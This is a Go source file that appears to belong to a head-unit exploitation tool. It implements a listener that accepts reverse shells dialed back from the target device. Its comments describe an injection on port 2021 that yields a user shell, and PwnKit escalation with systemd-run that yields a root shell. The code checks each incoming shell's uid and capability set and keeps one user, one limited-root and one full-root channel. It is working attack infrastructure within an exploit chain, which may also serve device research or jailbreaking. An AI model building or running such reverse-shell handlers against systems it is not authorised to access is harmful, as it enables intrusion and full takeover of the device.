package main

import (
	"fmt"
	"net"
	"strings"
	"sync"
	"time"
)

// ChannelServer listens on :4004 for shells that the head unit dials back to us.
// Two kinds arrive here:
//   - user shell (uid 1013) created by the GCF :2021 injection
//   - full-capability root shell created by PwnKit + systemd-run (the "root channel")
//
// The listener stays up for the whole session. The first shell of each kind is kept; later
// duplicates are closed.
type ChannelServer struct {
	d      *Daemon
	ln     *net.TCPListener
	cancel <-chan struct{}

	mu      sync.Mutex
	root    *ShellConn
	limited *ShellConn
	user    *ShellConn
	closed  bool
}

func newChannelServer(d *Daemon, cancel <-chan struct{}) (*ChannelServer, error) {
	addr, err := net.ResolveTCPAddr("tcp4", fmt.Sprintf("0.0.0.0:%d", rootPort))
	if err != nil {
		return nil, err
	}
	ln, err := net.ListenTCP("tcp4", addr)
	if err != nil {
		return nil, fmt.Errorf("cannot listen on :%d: %w", rootPort, err)
	}
	s := &ChannelServer{d: d, ln: ln, cancel: cancel}
	go s.acceptLoop()
	return s, nil
}

func (s *ChannelServer) acceptLoop() {
	for {
		c, err := s.ln.AcceptTCP()
		if err != nil {
			s.mu.Lock()
			closed := s.closed
			s.mu.Unlock()
			if closed {
				return
			}
			if ne, ok := err.(net.Error); ok && ne.Temporary() {
				time.Sleep(100 * time.Millisecond)
				continue
			}
			return
		}
		_ = c.SetKeepAlive(true)
		_ = c.SetKeepAlivePeriod(15 * time.Second)
		go s.identify(c)
	}
}

func (s *ChannelServer) identify(c *net.TCPConn) {
	sc := newShellConn(c, s.cancel)
	out, err := sc.Exec("id; grep CapEff /proc/self/status", 5*time.Second)
	if err != nil {
		out, err = sc.Exec("id; grep CapEff /proc/self/status", 4*time.Second)
	}
	if err != nil {
		_ = c.Close()
		return
	}
	uid := -1
	if i := strings.Index(out, "uid="); i >= 0 {
		_, _ = fmt.Sscanf(out[i:], "uid=%d", &uid)
	}
	isRoot := strings.Contains(out, "3fffffffff") && uid == 0
	if isRoot {
		s.mu.Lock()
		defer s.mu.Unlock()
		if s.closed {
			sc.Close()
			return
		}
		// The on-HU root-channel loop only opens a new connection after the previous pipeline
		// exits, so a fresh full-capability connection always supersedes the stored one. Replace
		// it even if the daemon has not yet noticed the old socket dying, otherwise redials from
		// the head unit get rejected and the session is left with a dead root channel.
		if s.root != nil {
			if !s.root.Closed() {
				s.d.logf("Replacing stale full-capability root channel with a fresh redial")
			}
			s.root.Close()
		}
		s.root = sc
		s.d.logf("Full-capability root shell connected from %s", c.RemoteAddr())
		return
	}
	// PwnKit's /tmp/.pkroot process is uid 0 with a restricted capability set (it has
	// CAP_SYS_ADMIN but not CAP_DAC_OVERRIDE / CAP_MAC_OVERRIDE). It is still very useful:
	// root owns the files we need to patch. Keep one such shell as the "limited root" channel.
	if uid == 0 {
		s.mu.Lock()
		defer s.mu.Unlock()
		if s.closed {
			sc.Close()
			return
		}
		if s.limited != nil && !s.limited.Closed() {
			sc.Close()
			return
		}
		s.limited = sc
		s.d.logf("Limited root shell connected from %s (uid 0, no DAC/MAC override)", c.RemoteAddr())
		return
	}
	if uid != 1013 {
		sc.Close()
		return
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		sc.Close()
		return
	}
	if s.user != nil && !s.user.Closed() {
		sc.Close()
		return
	}
	s.user = sc
	s.d.logf("Unprivileged head-unit shell connected (uid 1013) from %s", c.RemoteAddr())
}

func (s *ChannelServer) Root() *ShellConn {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.root != nil && s.root.Closed() {
		s.root = nil
	}
	return s.root
}

func (s *ChannelServer) User() *ShellConn {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.user != nil && s.user.Closed() {
		s.user = nil
	}
	return s.user
}

func (s *ChannelServer) Limited() *ShellConn {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.limited != nil && s.limited.Closed() {
		s.limited = nil
	}
	return s.limited
}

func (s *ChannelServer) WaitLimited(timeout time.Duration) *ShellConn {
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if l := s.Limited(); l != nil {
			return l
		}
		if !sleepCancel(100*time.Millisecond, s.cancel) {
			return nil
		}
	}
	return s.Limited()
}

func (s *ChannelServer) WaitRoot(timeout time.Duration) *ShellConn {
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if r := s.Root(); r != nil {
			return r
		}
		if !sleepCancel(100*time.Millisecond, s.cancel) {
			return nil
		}
	}
	return s.Root()
}

func (s *ChannelServer) WaitUser(timeout time.Duration) *ShellConn {
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if u := s.User(); u != nil {
			return u
		}
		if !sleepCancel(100*time.Millisecond, s.cancel) {
			return nil
		}
	}
	return s.User()
}

func (s *ChannelServer) Close() {
	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		return
	}
	s.closed = true
	root, user, limited := s.root, s.user, s.limited
	s.root, s.user, s.limited = nil, nil, nil
	s.mu.Unlock()
	_ = s.ln.Close()
	if root != nil {
		root.Close()
	}
	if user != nil {
		user.Close()
	}
	if limited != nil {
		limited.Close()
	}
}
